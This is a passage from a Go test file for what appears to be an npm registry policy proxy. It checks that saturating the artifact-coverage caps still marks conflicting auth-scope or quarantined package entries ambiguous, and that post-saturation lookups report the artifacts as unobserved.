		}
	})

	// 2. Global capacity saturation must NOT hide a conflicting auth context or
	//    unresolved quarantine behind a previously positive coverage entry.
	t.Run("capacity_saturation_cannot_hide_conflict_or_quarantine", func(t *testing.T) {
		srv := newTestServer(t)

		// Record two positive deliveries before saturation.
		deliver := func(pkg, scope string) {
			srv.recordRunEvent(tarballEvalResult{
				decision: model.PolicyDecision{
					Decision: model.DecisionAllowFastLane,
					Delta:    model.DeltaReport{Package: pkg, NewVersion: "1.0.0", NewSHA512: sha512Hex},
				},
				tarballSHA512: sha512Hex,
			}, versionMeta{version: "1.0.0", integrity: sri512}, scope, pkg+"-1.0.0.tgz", true, srv.nextRunAttemptSeq())
		}
		deliver("target-conflict", "auth:tenant-a")
		deliver("target-quarantine", "auth:tenant-a")
		deliver("target-untouched", "auth:tenant-a")

		if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", "target-conflict", "1.0.0", sha512Hex, sri512); !ok || k != CoverageEvaluatedFresh {
			t.Fatalf("pre-saturation lookup failed: (%q, %v)", k, ok)
		}

		// Fill observedPrimary and observedQuarantinedAuth to their caps directly
		// so the test exercises exact boundary saturation quickly.
		tkr := srv.runTracker
		tkr.mu.Lock()
		for i := len(tkr.observedPrimary); i < maxTrackedCoverageArtifacts; i++ {
			var k [32]byte
			k[0] = byte(i)
			k[1] = byte(i >> 8)
			k[2] = byte(i >> 16)
			k[3] = 0xAA
			tkr.observedPrimary[k] = CoverageEvaluatedFresh
		}
		for i := len(tkr.observedQuarantinedAuth); i < maxTrackedCoverageArtifacts*2; i++ {
			var k [32]byte
			k[0] = byte(i)
			k[1] = byte(i >> 8)
			k[2] = byte(i >> 16)
			k[3] = 0xBB
			tkr.observedQuarantinedAuth[k] = quarantinedAuthScopes{saturated: true}
		}
		tkr.mu.Unlock()

		// Conflicting auth scope arrives AFTER observedPrimary is saturated.
		deliver("target-conflict", "auth:tenant-b")

		// Quarantine arrives AFTER observedQuarantinedAuth is saturated.
		srv.recordRunEvent(tarballEvalResult{
			decision: model.PolicyDecision{
				Decision: model.DecisionQuarantine,
				Reason:   "quarantined after saturation",
				Delta:    model.DeltaReport{Package: "target-quarantine", NewVersion: "1.0.0", NewSHA512: sha512Hex},
			},
			tarballSHA512: sha512Hex,
		}, versionMeta{version: "1.0.0", integrity: sri512}, "auth:tenant-b", "target-quarantine-1.0.0.tgz", false, srv.nextRunAttemptSeq())

		rkConflict := coverageRegistryDigestKey("https://registry.npmjs.org", "target-conflict", "1.0.0", "sha512:"+sha512Hex)
		rkQuar := coverageRegistryDigestKey("https://registry.npmjs.org", "target-quarantine", "1.0.0", "sha512:"+sha512Hex)

		tkr.mu.Lock()
		conflictEntry := tkr.observedLookup[rkConflict]
		quarEntry := tkr.observedLookup[rkQuar]
		truncated := tkr.coverageTruncated
		tkr.mu.Unlock()

		if !truncated {
			t.Fatal("expected coverageTruncated=true after capacity saturation")
		}
		if !conflictEntry.ambiguous {
			t.Fatalf("expected existing observedLookup entry for target-conflict to be marked ambiguous even after saturation, got %+v", conflictEntry)
		}
		if !quarEntry.ambiguous {
			t.Fatalf("expected existing observedLookup entry for target-quarantine to be invalidated on saturated quarantine, got %+v", quarEntry)
		}
		for _, pkg := range []string{"target-conflict", "target-quarantine", "target-untouched"} {
			if k, ok := srv.LookupObservedArtifact("https://registry.npmjs.org", pkg, "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
				t.Fatalf("post-saturation LookupObservedArtifact(%s) = (%q, %v), want CoverageUnobserved", pkg, k, ok)
			}
			if k, ok := srv.LookupObservedArtifactInAuthScope("https://registry.npmjs.org", "auth:tenant-a", pkg, "1.0.0", sha512Hex, sri512); ok || k != CoverageUnobserved {
				t.Fatalf("post-saturation LookupObservedArtifactInAuthScope(%s) = (%q, %v), want CoverageUnobserved", pkg, k, ok)
			}
		}
	})
}
